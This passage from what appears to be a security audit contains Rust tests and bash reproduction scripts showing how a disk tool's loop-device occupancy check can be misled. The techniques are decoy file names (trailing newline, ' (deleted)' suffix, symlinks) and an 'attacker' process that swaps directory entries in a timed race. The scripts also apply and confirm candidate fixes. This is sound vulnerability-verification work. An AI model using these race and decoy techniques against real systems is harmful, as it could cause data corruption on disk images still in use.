                Err(LoopBackingError::NodeUnopenable(io::Error::from_raw_os_error(
                    libc::EACCES,
                )))
            },
            |name| observe_sysfs_backing(sysfs, name),
        )
        .expect("occupancy probe returns Ok")
    }

    fn probe_kernel_ok(
        sysfs: &Path,
        swaps: &Path,
        target_path: &Path,
        target_id: (u64, u64),
        kernel_backing_id: (u64, u64),
    ) -> Occupancy {
        image_occupancy_source(
            sysfs,
            swaps,
            OccupancySource::Path(target_path),
            target_id,
            false,
            move |_| Ok(LoopBacking::Identity(kernel_backing_id.0, kernel_backing_id.1)),
            |name| observe_sysfs_backing(sysfs, name),
        )
        .expect("occupancy probe returns Ok")
    }

    #[test]
    fn r1_trailing_newline_trims_into_decoy_identity_and_idle() {
        if child_euid_1000() {
            let base = std::path::PathBuf::from(std::env::var("R1_G1_BASE").unwrap());
            drop_to_1000();
            let sysfs = base.join("sysfs");
            let swaps = base.join("swaps");
            let dir = base.join("d");
            let target_nl = dir.join("img\n");
            let decoy = dir.join("img");
            let t_id = identity_of(&target_nl);
            let d_id = identity_of(&decoy);
            assert_ne!(t_id, d_id);

            let obs = observe_sysfs_backing(&sysfs, "loop7");
            eprintln!("[OBS] newline obs = {obs:?}; true loop backing inode T = {t_id:?}; decoy inode D = {d_id:?}");
            let occ = probe_unopenable(&sysfs, &swaps, OccupancySource::Path(&target_nl), t_id);
            eprintln!("[OBS] newline image_occupancy_source (loop node unopenable, allow_dm=false) = {occ:?}");
            assert!(!matches!(occ, Occupancy::Idle), "safety violated: bound target reported Idle");
            assert_ne!(
                obs,
                UnopenableLoopBacking::IdentityResolved {
                    dev: d_id.0,
                    ino: d_id.1,
                    replaceable: PathReplaceability::NonReplaceable,
                },
                "must not resolve loop backing to decoy inode"
            );

            let occ_used = probe_kernel_ok(&sysfs, &swaps, &target_nl, t_id, t_id);
            eprintln!("[OBS] newline control A (loop node open, LOOP_GET_STATUS64 = T) = {occ_used:?}");
            assert!(matches!(occ_used, Occupancy::Used { .. }));

            // Control B: Replaceable ancestor (udir pre-chowned to 1000 by parent).
            let udir = base.join("udir");
            let ut_id = identity_of(&udir.join("target.img"));
            let uocc = probe_unopenable(
                &base.join("usysfs"),
                &swaps,
                OccupancySource::Path(&udir.join("target.img")),
                ut_id,
            );
            eprintln!("[OBS] newline control B (same decoy layout, ancestor udir owned by euid 1000 => Replaceable) = {uocc:?}");
            assert!(matches!(uocc, Occupancy::Unknown { .. }));
            return;
        }

        let base = Path::new("/srv").join(format!("r1g1_nl_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        make_root_dir(&base);
        let dir = base.join("d");
        make_root_dir(&dir);
        make_file(&dir.join("img\n"), 0x00);
        make_file(&dir.join("img"), 0xAA);
        write_fake_loop(
            &base.join("sysfs"),
            "loop7",
            format!("{}/img\n\n", dir.display()).as_bytes(),
        );
        empty_swaps(&base.join("swaps"));

        let udir = base.join("udir");
        make_root_dir(&udir);
        make_file(&udir.join("target.img"), 0x00);
        make_file(&udir.join("img"), 0xAA);
        write_fake_loop(
            &base.join("usysfs"),
            "loop7",
            format!("{}/img\n", udir.display()).as_bytes(),
        );
        let c_udir = std::ffi::CString::new(udir.as_os_str().as_bytes()).unwrap();
        assert_eq!(unsafe { libc::chown(c_udir.as_ptr(), 1000, 1000) }, 0);

        let child_ok = run_in_child("r1_trailing_newline_trims_into_decoy_identity_and_idle", &base);
        std::fs::remove_dir_all(&base).unwrap();
        assert!(child_ok, "child safety assertion failed");
    }

    #[test]
    fn r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle() {
        if child_euid_1000() {
            let base = std::path::PathBuf::from(std::env::var("R1_G1_BASE").unwrap());
            drop_to_1000();
            let sysfs = base.join("sysfs");
            let swaps = base.join("swaps");
            let alias = base.join("alias_dir").join("alias");
            let decoy = base.join("dir").join("foo (deleted)");
            let t_id = identity_of(&alias);
            let d_id = identity_of(&decoy);
            assert_ne!(t_id, d_id);

            let obs = observe_sysfs_backing(&sysfs, "loop6");
            eprintln!("[OBS] (deleted) obs = {obs:?}; true bound inode T = {t_id:?}; literal '(deleted)' decoy inode D = {d_id:?}");
            let occ = probe_unopenable(&sysfs, &swaps, OccupancySource::Path(&alias), t_id);
            eprintln!("[OBS] (deleted) image_occupancy_source Path = {occ:?}");
            let handle = std::fs::File::open(&alias).unwrap();
            let occ_handle = probe_unopenable(
                &sysfs,
                &swaps,
                OccupancySource::File {
                    file: &handle,
                    label: &alias,
                },
                t_id,
            );
            eprintln!("[OBS] (deleted) image_occupancy_source File(handle, mirrors occupancy_attached_to) = {occ_handle:?}");
            assert!(!matches!(occ, Occupancy::Idle), "safety violated: bound target reported Idle");
            assert!(!matches!(occ_handle, Occupancy::Idle), "handle source reported Idle");
            assert_ne!(
                obs,
                UnopenableLoopBacking::IdentityResolved {
                    dev: d_id.0,
                    ino: d_id.1,
                    replaceable: PathReplaceability::NonReplaceable,
                },
                "must not resolve loop backing to decoy inode"
            );

            let occ_used = probe_kernel_ok(&sysfs, &swaps, &alias, t_id, t_id);
            eprintln!("[OBS] (deleted) control A (loop node open, kernel identity = T) = {occ_used:?}");
            assert!(matches!(occ_used, Occupancy::Used { .. }));
            return;
        }

        let base = Path::new("/srv").join(format!("r1g1_del_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        make_root_dir(&base);
        make_root_dir(&base.join("dir"));
        make_root_dir(&base.join("alias_dir"));
        let foo = base.join("dir").join("foo");
        make_file(&foo, 0x00);
        std::fs::hard_link(&foo, base.join("alias_dir").join("alias")).unwrap();
        let open_foo = std::fs::File::open(&foo).unwrap();
        std::fs::remove_file(&foo).unwrap();
        make_file(&base.join("dir").join("foo (deleted)"), 0x55);

        // Ordinary-file observation of kernel d_path output on this live 5.15.120 kernel:
        let fd_meta = open_foo.metadata().unwrap();
        let dpath_str = std::fs::read_link(format!("/proc/self/fd/{}", open_foo.as_raw_fd())).unwrap();
        eprintln!("[OBS] live 5.15.120 ordinary-file readlink(/proc/self/fd) after unlink = {dpath_str:?}");
        assert_eq!(
            dpath_str,
            std::path::PathBuf::from(format!("{} (deleted)", foo.display()))
        );
        let reopened_via_dpath = std::fs::symlink_metadata(&dpath_str).unwrap();
        assert_eq!(
            (reopened_via_dpath.dev(), reopened_via_dpath.ino()),
            identity_of(&base.join("dir").join("foo (deleted)"))
        );
        assert_ne!(
            (fd_meta.dev(), fd_meta.ino()),
            (reopened_via_dpath.dev(), reopened_via_dpath.ino())
        );

        write_fake_loop(
            &base.join("sysfs"),
            "loop6",
            format!("{} (deleted)\n", foo.display()).as_bytes(),
        );
        empty_swaps(&base.join("swaps"));
        let child_ok = run_in_child("r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle", &base);
        drop(open_foo);
        std::fs::remove_dir_all(&base).unwrap();
        assert!(child_ok, "child safety assertion failed");
    }

    #[test]
    fn r1_non_utf8_and_edge_trailing_newline_directions() {
        if child_euid_1000() {
            let base = std::path::PathBuf::from(std::env::var("R1_G1_BASE").unwrap());
            drop_to_1000();
            let swaps = base.join("swaps");

            let sys_nu = base.join("sys_nu");
            let obs_nu = observe_sysfs_backing(&sys_nu, "loop_nu");
            let real_t = identity_of(&base.join("d").join("target.img"));
            let occ_nu = probe_unopenable(
                &sys_nu,
                &swaps,
                OccupancySource::Path(&base.join("d").join("target.img")),
                real_t,
            );
            eprintln!("[OBS] non-UTF-8 backing_file obs = {obs_nu:?}, occupancy = {occ_nu:?}");
            assert_eq!(obs_nu, UnopenableLoopBacking::AttributeUnreadable);
            match &occ_nu {
                Occupancy::Unknown { why } => assert!(why.contains("sysfs backing_file cannot be read"), "unexpected why: {why}"),
                other => panic!("expected Unknown, got {other:?}"),
            }

            let sys_b = base.join("sys_b");
            let only_nl_target = base.join("d2").join("\n");
            let only_nl_id = identity_of(&only_nl_target);
            let obs_b = observe_sysfs_backing(&sys_b, "loop_onlynl");
            let occ_b = probe_unopenable(
                &sys_b,
                &swaps,
                OccupancySource::Path(&only_nl_target),
                only_nl_id,
            );
            eprintln!("[OBS] filename-only-newline ('/d2/\\n') obs = {obs_b:?}, occupancy = {occ_b:?}");
            assert!(!matches!(occ_b, Occupancy::Idle), "pure-newline filename must not be Idle");
assert!(matches!(&occ_b, Occupancy::Unknown { .. } | Occupancy::Used { .. }), "expected Unknown or Used, got {occ_b:?}");

            let sys_c = base.join("sys_c");
            let mid_nl_target = base.join("d").join("a\nb.img");
            let mid_id = identity_of(&mid_nl_target);
            let obs_c = observe_sysfs_backing(&sys_c, "loop_midnl");
            let occ_c = probe_unopenable(
                &sys_c,
                &swaps,
                OccupancySource::Path(&mid_nl_target),
                mid_id,
            );
            eprintln!("[OBS] interior-newline ('a\\nb.img') obs = {obs_c:?}, occupancy = {occ_c:?}");
            let _ = mid_id;
            assert!(matches!(obs_c, UnopenableLoopBacking::IdentityResolved { .. } | UnopenableLoopBacking::IdentityUnresolved));
            assert!(!matches!(occ_c, Occupancy::Idle));
            return;
        }

        let base = Path::new("/srv").join(format!("r1g1_edges_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        make_root_dir(&base);
        make_root_dir(&base.join("d"));
        make_file(&base.join("d").join("target.img"), 0x00);
        let mut raw_nu = Vec::new();
        raw_nu.extend_from_slice(format!("{}/bad", base.join("d").display()).as_bytes());
        raw_nu.push(0xff);
        raw_nu.extend_from_slice(b".img\n");
        write_fake_loop(&base.join("sys_nu"), "loop_nu", &raw_nu);

        make_root_dir(&base.join("d2"));
        make_file(&base.join("d2").join("\n"), 0x00);
        write_fake_loop(
            &base.join("sys_b"),
            "loop_onlynl",
            format!("{}/\n\n", base.join("d2").display()).as_bytes(),
        );

        make_file(&base.join("d").join("a\nb.img"), 0x00);
        write_fake_loop(
            &base.join("sys_c"),
            "loop_midnl",
            format!("{}/a\nb.img\n", base.join("d").display()).as_bytes(),
        );
        empty_swaps(&base.join("swaps"));

        let child_ok = run_in_child("r1_non_utf8_and_edge_trailing_newline_directions", &base);
        std::fs::remove_dir_all(&base).unwrap();
        assert!(child_ok, "child safety assertion failed");
    }

    #[test]
    fn r1_intermediate_symlink_and_foreign_path_userspace_half() {
        if child_euid_1000() {
            let base = std::path::PathBuf::from(std::env::var("R1_G1_BASE").unwrap());
            drop_to_1000();
            let sysfs = base.join("sysfs");
            let swaps = base.join("swaps");

            let symlink_leaf_path = base.join("ns_a").join("sub").join("img");
            let decoy_id = identity_of(&symlink_leaf_path);
            let true_target = base.join("ns_b").join("img");
            let t_id = identity_of(&true_target);
            assert_ne!(decoy_id, t_id);
            let obs = observe_sysfs_backing(&sysfs, "loop_link");
            eprintln!("[OBS] intermediate-symlink path obs = {obs:?}; decoy via symlink = {decoy_id:?}; true target = {t_id:?}");
            let occ = probe_unopenable(
                &sysfs,
                &swaps,
                OccupancySource::Path(&true_target),
                t_id,
            );
            eprintln!("[OBS] foreign-path/intermediate-symlink occupancy = {occ:?}");
            let occ_plain = probe_unopenable(
                &base.join("plain_sysfs"),
                &swaps,
                OccupancySource::Path(&true_target),
                t_id,
            );
            eprintln!("[OBS] plain foreign/overmount decoy string (no symlink, NonReplaceable) occupancy = {occ_plain:?}");
            assert!(!matches!(occ, Occupancy::Idle), "safety violated: bound target reported Idle");
            assert!(!matches!(occ_plain, Occupancy::Idle), "foreign/overmount decoy string produced Idle");
            assert_ne!(
                obs,
                UnopenableLoopBacking::IdentityResolved {
                    dev: decoy_id.0,
                    ino: decoy_id.1,
                    replaceable: PathReplaceability::NonReplaceable,
                },
                "must not treat symlink target decoy as bound inode"
            );
            return;
        }

        let base = Path::new("/srv").join(format!("r1g1_link_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        make_root_dir(&base);
        make_root_dir(&base.join("real_dir"));
        make_file(&base.join("real_dir").join("img"), 0xAA); // decoy
        make_root_dir(&base.join("ns_a"));
        std::os::unix::fs::symlink(base.join("real_dir"), base.join("ns_a").join("sub")).unwrap();
        make_root_dir(&base.join("ns_c"));
        make_file(&base.join("ns_c").join("img"), 0xAA); // plain decoy

        make_root_dir(&base.join("ns_b"));
        make_file(&base.join("ns_b").join("img"), 0x00); // true target inode

        write_fake_loop(
            &base.join("sysfs"),
            "loop_link",
            format!("{}/sub/img\n", base.join("ns_a").display()).as_bytes(),
        );
        write_fake_loop(
            &base.join("plain_sysfs"),
            "loop_link",
            format!("{}/img\n", base.join("ns_c").display()).as_bytes(),
        );
        empty_swaps(&base.join("swaps"));
        let child_ok = run_in_child("r1_intermediate_symlink_and_foreign_path_userspace_half", &base);
        std::fs::remove_dir_all(&base).unwrap();
        assert!(child_ok, "child safety assertion failed");
    }
}

RS_EOF

export CARGO_TARGET_DIR="$WORK/target"
cd "$WORK/src" || exit 91

run_one() {
  local label="$1" filter="$2" expect_rc="$3"
  cargo test --offline --lib "$filter" -- --exact --test-threads=1 --nocapture > "$WORK/${label}.log" 2>&1
  local rc=$?
  local line
  line="$(grep 'test result:' "$WORK/${label}.log" | tail -n 1)"
  echo "CASE ${label} filter=${filter} exit=${rc} expected_exit=${expect_rc} :: ${line}"
  if [ "$rc" -ne "$expect_rc" ]; then
    cat "$WORK/${label}.log"
    exit 95
  fi
  grep '\[OBS\]' "$WORK/${label}.log" || true
}

T1='platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle'
T2='platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle'
T4='platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half'
TC='platform::linux::occupancy::r1_g1_tests::r1_non_utf8_and_edge_trailing_newline_directions'

echo '=== STAGE 0: unmodified b885761 (safety assertions must be RED for T1,T2,T4; controls GREEN) ==='
run_one s0_t1 "$T1" 101
run_one s0_t2 "$T2" 101
run_one s0_t4 "$T4" 101
run_one s0_tc "$TC" 0

python3 - "$WORK/src/src/platform/linux/occupancy.rs" <<'PYEOF' || exit 96
from pathlib import Path
import sys
p = Path(sys.argv[1]); s = p.read_text()
old = "let trimmed = backing.trim_end_matches('\\n');"
new = "let trimmed = backing.strip_suffix('\\n').unwrap_or(&backing);"
assert s.count(old) == 1
p.write_text(s.replace(old, new))
PYEOF

echo '=== STAGE 1: only strip_suffix(one newline) ==='
run_one s1_t1 "$T1" 0
run_one s1_t2 "$T2" 101
run_one s1_t4 "$T4" 101

python3 - "$WORK/src/src/platform/linux/occupancy.rs" <<'PYEOF' || exit 97
from pathlib import Path
import sys
p = Path(sys.argv[1]); s = p.read_text()
old = "observe_backing_path_identity(std::path::Path::new(trimmed))"
new = "{ let _ = &trimmed; UnopenableLoopBacking::IdentityUnresolved }"
assert s.count(old) == 1
p.write_text(s.replace(old, new))
PYEOF

echo '=== STAGE 2: non-empty sysfs path fallback conservative (IdentityUnresolved -> Unknown), keep empty Unbound ==='
run_one s2_t1 "$T1" 0
run_one s2_t2 "$T2" 0
run_one s2_t4 "$T4" 0
run_one s2_tc "$TC" 0
echo 'ALL_STAGES_EXPECTED_RESULTS_CONFIRMED'

```
文件快照：run_third_owner_barrier_repro.sh
```
#!/usr/bin/env bash
# Deterministic cross-process FIFO barrier repro for third-party directory-owner swap window.
set -u
SRC_ROOT="${1:-/workspace}"
WORK="$(mktemp -d /tmp/diskedit-f3-verify.XXXXXX)"
RUN_DIR="/opt/diskedit-f3-barrier-$$"
if [ -e "$RUN_DIR" ]; then
  echo "refusing pre-existing $RUN_DIR" >&2
  exit 98
fi
cleanup() { rm -rf "$WORK" "$RUN_DIR"; }
trap cleanup EXIT
mkdir -p "$WORK/src"
tar -C "$SRC_ROOT" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C "$WORK/src" -xf - || exit 90
[ ! -f "$SRC_ROOT/Cargo.lock" ] || cp "$SRC_ROOT/Cargo.lock" "$WORK/src/Cargo.lock"
cat >> "$WORK/src/src/platform/linux/occupancy.rs" <<'RS_EOF'


#[cfg(test)]
mod f3_det_repro {
    use super::*;
    use std::ffi::CString;
    use std::io::{Read, Write};
    use std::os::unix::ffi::OsStrExt;
    use std::os::unix::fs::PermissionsExt;
    use std::fs::OpenOptions;
    use std::process::{Command, Stdio};

    fn drop_ids(uid: u32, gid: u32) {
        unsafe {
            assert_eq!(libc::setgroups(0, std::ptr::null()), 0);
            assert_eq!(libc::setresgid(gid, gid, gid), 0);
            assert_eq!(libc::setresuid(uid, uid, uid), 0);
            assert_eq!(libc::geteuid(), uid);
        }
    }

    #[test]
    fn f3_deterministic_third_party_owner_window() {
        let role = std::env::var("F3_ROLE").unwrap_or_default();
        let base = std::path::PathBuf::from(std::env::var("F3_BASE").unwrap());
        let d = base.join("d");
        if role == "attacker" {
            drop_ids(500, 500);
            let mut req = OpenOptions::new().read(true).write(true).open(base.join("req.fifo")).unwrap();
            let mut ack = OpenOptions::new().read(true).write(true).open(base.join("ack.fifo")).unwrap();
            let mut b = [0u8; 1];
            req.read_exact(&mut b).unwrap();
            let dirfd = unsafe { libc::open(CString::new(d.as_os_str().as_bytes()).unwrap().as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY) };
            assert!(dirfd >= 0);
            let c1 = CString::new("img").unwrap();
            let c2 = CString::new("other").unwrap();
            let rc = unsafe { libc::syscall(libc::SYS_renameat2, dirfd, c1.as_ptr(), dirfd, c2.as_ptr(), libc::RENAME_EXCHANGE) };
            assert_eq!(rc, 0, "attacker uid=500 exchange failed");
            unsafe { libc::close(dirfd); }
            ack.write_all(b"x").unwrap();
            ack.flush().unwrap();
            return;
        }

        drop_ids(1000, 1000);
        let sysfs = base.join("sys");
        let swaps = base.join("swaps");
        let alias = base.join("alias.img");
        let t_id = {
            let m = std::fs::metadata(&alias).unwrap();
            (m.dev(), m.ino())
        };
        let p_str = format!("{}/img", d.display());
        let p = Path::new(&p_str);
        let acc = unsafe { libc::access(CString::new(d.as_os_str().as_bytes()).unwrap().as_ptr(), libc::W_OK) };
        let chain = path_chain_manipulability(p);
        assert!(acc != 0 && chain == PathReplaceability::NonReplaceable);

        // Control 1: no exchange -> real observe_sysfs_backing sees T at p -> Used.
        let control = image_occupancy_source(
            &sysfs, &swaps, OccupancySource::Path(&alias), t_id, false,
            |_| Err(LoopBackingError::NodeUnopenable(io::Error::from_raw_os_error(libc::EACCES))),
            |name| observe_sysfs_backing(&sysfs, name),
        ).unwrap();
        assert!(matches!(control, Occupancy::Used { .. }), "control must be Used: {control:?}");

        // Exchange window: exact read_to_string from production path, deterministic barrier with
        // distinct uid=500 process, then exact trim + real observe_backing_path_identity.
        let occ = image_occupancy_source(
            &sysfs, &swaps, OccupancySource::Path(&alias), t_id, false,
            |_| Err(LoopBackingError::NodeUnopenable(io::Error::from_raw_os_error(libc::EACCES))),
            |_name| {
                let mut req = OpenOptions::new().read(true).write(true).open(base.join("req.fifo")).unwrap();
                let mut ack = OpenOptions::new().read(true).write(true).open(base.join("ack.fifo")).unwrap();
                let raw = std::fs::read_to_string(sysfs.join("block/loop5/loop/backing_file")).unwrap();
                req.write_all(b"r").unwrap();
                req.flush().unwrap();
                let mut b = [0u8; 1];
                ack.read_exact(&mut b).unwrap();
                let trimmed = raw.trim_end_matches('\n');
                observe_backing_path_identity(Path::new(trimmed))
            },
        ).unwrap();
        println!("F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret={acc} chain={chain:?} control_no_exchange={control:?} after_barrier_exchange={occ:?}");
        assert!(!matches!(occ, Occupancy::Idle), "SAFETY_VIOLATION: still-bound loop target reported Idle");
    }

    #[test]
    fn f3_outer_launcher() {
        if std::env::var("F3_ROLE").is_ok() { return; }
        let base = std::path::PathBuf::from(std::env::var("F3_RUN_DIR").unwrap());
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir(&base).unwrap();
        std::fs::set_permissions(&base, std::fs::Permissions::from_mode(0o755)).unwrap();
        let d = base.join("d");
        std::fs::create_dir(&d).unwrap();
        let cd = CString::new(d.as_os_str().as_bytes()).unwrap();
        assert_eq!(unsafe { libc::chown(cd.as_ptr(), 500, 500) }, 0);
        assert_eq!(unsafe { libc::chmod(cd.as_ptr(), 0o755) }, 0);
        for (name, byte) in [("img", 0u8), ("other", 0x55u8)] {
            let p = d.join(name);
            let mut f = std::fs::File::create(&p).unwrap();
            std::io::Write::write_all(&mut f, &vec![byte; 1024 * 1024]).unwrap();
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o644)).unwrap();
        }
        std::fs::hard_link(d.join("img"), base.join("alias.img")).unwrap();
        let sys_loop = base.join("sys/block/loop5/loop");
        std::fs::create_dir_all(&sys_loop).unwrap();
        std::fs::write(sys_loop.join("backing_file"), format!("{}/img\n", d.display())).unwrap();
        std::fs::write(base.join("swaps"), b"Filename Type Size Used Priority\n").unwrap();
        for f in ["req.fifo", "ack.fifo"] {
            let fp = base.join(f);
            let cfp = CString::new(fp.as_os_str().as_bytes()).unwrap();
            assert_eq!(unsafe { libc::mkfifo(cfp.as_ptr(), 0o666) }, 0);
            std::fs::set_permissions(&fp, std::fs::Permissions::from_mode(0o666)).unwrap();
        }

        let exe = std::env::current_exe().unwrap();
        let spawn_role = |role: &str| -> std::process::Child {
            Command::new(&exe)
                .arg("--exact").arg("platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window")
                .arg("--test-threads=1").arg("--nocapture")
                .env("F3_ROLE", role).env("F3_BASE", &base)
                .stdout(Stdio::piped()).stderr(Stdio::piped())
                .spawn().unwrap()
        };

        let att = spawn_role("attacker");
        let vic = spawn_role("victim");
        let vout = vic.wait_with_output().unwrap();
        let aout = att.wait_with_output().unwrap();
        let _ = std::fs::remove_dir_all(&base);
        println!("ATTACKER_EXIT={} VICTIM_EXIT={}", aout.status, vout.status);
        println!("VICTIM_STDOUT:\n{}", String::from_utf8_lossy(&vout.stdout));
        println!("VICTIM_STDERR:\n{}", String::from_utf8_lossy(&vout.stderr));
        assert!(aout.status.success(), "attacker failed");
        assert!(vout.status.success(), "victim safety test failed (expected RED before fix)");
    }
}

RS_EOF

export CARGO_TARGET_DIR="$WORK/target"
cd "$WORK/src" || exit 91
FILTER='platform::linux::occupancy::f3_det_repro::f3_outer_launcher'

run_stage() {
  local label="$1" expect_rc="$2"
  F3_RUN_DIR="$RUN_DIR" cargo test --offline --lib "$FILTER" -- --exact --test-threads=1 --nocapture > "$WORK/${label}.log" 2>&1
  local rc=$?
  local line
  line="$(grep 'test result:' "$WORK/${label}.log" | tail -n 1)"
  echo "STAGE ${label} exit=${rc} expected_exit=${expect_rc} :: ${line}"
  grep -E 'F3_DETERMINISTIC|ATTACKER_EXIT=' "$WORK/${label}.log" || true
  if [ "$rc" -ne "$expect_rc" ]; then
    cat "$WORK/${label}.log"
    exit 95
  fi
}

run_stage s0_original 101

python3 - "$WORK/src/src/platform/linux/occupancy.rs" <<'PYEOF' || exit 96
from pathlib import Path
import sys
p = Path(sys.argv[1]); s = p.read_text()
old = 'libc::access(c_dir.as_ptr(), libc::W_OK)'
new = 'libc::faccessat(libc::AT_FDCWD, c_dir.as_ptr(), libc::W_OK, libc::AT_EACCESS)'
assert s.count(old) == 1
p.write_text(s.replace(old, new))
PYEOF
run_stage s1_at_eaccess_only 101

python3 - "$WORK/src/src/platform/linux/occupancy.rs" <<'PYEOF' || exit 97
from pathlib import Path
import sys
p = Path(sys.argv[1]); s = p.read_text()
# Restore original access and ONLY disable non-target fallback identity skip.
old_a = 'libc::faccessat(libc::AT_FDCWD, c_dir.as_ptr(), libc::W_OK, libc::AT_EACCESS)'
new_a = 'libc::access(c_dir.as_ptr(), libc::W_OK)'
assert s.count(old_a) == 1
s = s.replace(old_a, new_a)
old_b = '''                    LoopFallback::Identity(dev, ino) => {
                        if !same_file_identity(target_identity, (dev, ino)) {
                            continue;
                        }
                    }'''
new_b = '''                    LoopFallback::Identity(dev, ino) => {
                        if !same_file_identity(target_identity, (dev, ino)) {
                            return Ok(Occupancy::Unknown {
                                why: format!("loop {name} non-empty sysfs fallback identity is not used to exclude target {}", path.display()),
                            });
                        }
                    }'''
assert s.count(old_b) == 1
s = s.replace(old_b, new_b)
p.write_text(s)
PYEOF
run_stage s2_no_non_target_skip 0
echo 'F3_ALL_DETERMINISTIC_STAGES_CONFIRMED'

```
  - run · `/tmp/diskedit-audit-scaffold/run_path_identity_occ_first.sh /workspace` · exit 0 · 主审亲自重跑（脚本复制 /workspace 到一次性 mktemp 目录，未改对象源）：exit 0，输出 `ALL_STAGES_EXPECTED_RESULTS_CONFIRMED`；Stage 0 的 T1/T2/T4 在打印 Path/Handle `occ = Idle` 后于非 Idle 安全断言 panic（子测试 exit 101），Stage 1 strip_suffix 使 M1 恢复 Used（exit 0）而 M2/M3 仍 101，Stage 2 保守 IdentityUnresolved 使全部安全用例转 Unknown（exit 0）。完整输出存档 /tmp/diskedit-audit-scaffold/occ-first-c007.log。 · 预期：重排后 Stage 0 的三个 Idle 用例必须先打印求值后的 `Occupancy::Idle` 再以 exit 101 失败（而非在 obs 断言提前中止），且修复对照按预期转绿
  - testimony · 独立证伪复核（独立上下文代理，falsification 判定表 C-007 行；属二手转述，主审未重跑其已清理的私有命名空间脚本） · 独立复核在其环境实测：M1 用 live `readlink(/proc/self/fd)` 字节（末尾确为原始 0x0a）+ '\n' 构造 backing_file，euid=1000 下 `chain=NonReplaceable`，`occ_path=Idle occ_file=Idle occ_handle=Idle control_used=Used`（测试 exit=0）；M2 用 live `readlink` 的 `.../foo (deleted)` 原样写 backing_file，三种 source 均 `Idle`；M3 在私有 user+mount namespace（uid_map 映射 0/500/1000、MS_PRIVATE、仅对自建 tmpfs 覆盖挂载）下实测内核侧 `d_path` 字符串指向被覆盖路径（live `d_path_of_T` 与实际绑定 inode T 不同），用户态 euid=1000 解析到覆盖层 D 且 `chain=NonReplaceable occ_handle=Idle control_loop_id_T=Used`。跨 PID 命名空间 `loop/backing_file` 原始字节仍未测。
- 反方：最强反方：1）M1/M2 的文件名组合与目录属主预置条件较特殊，正常用户镜像很少以换行结尾或预先存在 ` (deleted)` 诱饵；2）M3 依赖跨挂载命名空间、chroot 或 root/挂载属主预做覆盖挂载，本次未在真实 loop 上动态读取 5.15.120 sysfs 原始字节（内核侧仅为 v6.12 源码静态推导加普通文件 d_path 实证）；3）M4 涉及并发第三方换名，可能被审阅者解释进 `internals.md:45` 的时点并发限制。反方评估：1）特殊文件名组合不改变逻辑谓词已被证伪的事实，且 M1 在纯静态零竞态下稳定复现；2）M3 的跨命名空间内核原始字节确实未动态实测，故本条在 M3 子项严格标注证据等级并附交接实验，但 M1 与 M2 不依赖 M3 已足够推翻“NonReplaceable 下重开路径身份即可排除 loop”的一般命题；3）即便将 M4 整个豁免为时点并发，M1（多剥换行）和 M2（` (deleted)` 编码歧义）在探测前后零目录项变动的静态现场下仍确定返回 `Idle`，不受时点边界抗辩影响。`AT_EACCESS` 只能修 C-002，对本条 M1/M2/M4 中的 NonReplaceable 字面值真场景无效（M4 的 AT_EACCESS 阶段实测仍 RED）。
- 推翻条件：可观察推翻条件：若能证明内核 loop 的 `backing_file` 对 M1 做了换行转义、对 M2 未产生歧义后缀，或证明在 M1/M2 静态现场下 `observe_backing_path_identity` 解析出的 `(dev,ino)` 仍等于内核 `lo_backing_file` 的真实 inode（例如 `LOOP_GET_STATUS64` 对照），或证明给定真实内核原始字符串时本函数返回 `Unknown`/`Used` 而非 `Idle`，则对应子项不成立；若只有 M4 被证伪而 M1/M2 静态测试仍返回 Idle，本条仍由 M1/M2 独立支撑。
- 挂根：无；挂根缺口：四类路径重开错配共同的根因（把 `file_path` 文本在当前读者命名空间重开的结果加上当前 euid 目录权限当作内核 `lo_backing_file` 绑定身份证明）已由非目标跳过臂的单点移除变异与 `strip_suffix`/非空保守 Unknown 变异对照确认；对象源码未修改，真实 loop 在跨命名空间/detach/覆盖挂载下的内核原始字节补测与代码修复回归未实施，根因未关闭。
- 机制簇：path-string-backing-identity
- 记录者：主审 · 作用面：deployment_dependent

### C-008 · finding · active
- 所属格：S-014
- 陈述：
```
事实 → 影响：本次新增的测试与一处基线既有测试断言均弱于其测试名或承诺，经主审在未改生产代码的隔离副本上实际植入变异体并运行 `cargo test --offline --lib occupancy` 证实全绿存活（两次均为 42 passed; 0 failed，exit 0）：
1) `lstat` 身份复查失守：把 occupancy.rs:534 的 `if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {` 改为只查 `is_symlink()`（即完全删除 `lstat` 与句柄 `fstat` 的 dev/ino 一致性比对），测试 `backing_path_identity_opens_regular_file_and_rechecks_path_identity`（1916 行）依然通过——该测试名含 `rechecks_path_identity`，但测试体只调了一次正常路径，从未在 open 与 lstat 间制造身份变化或验证失配拒绝。
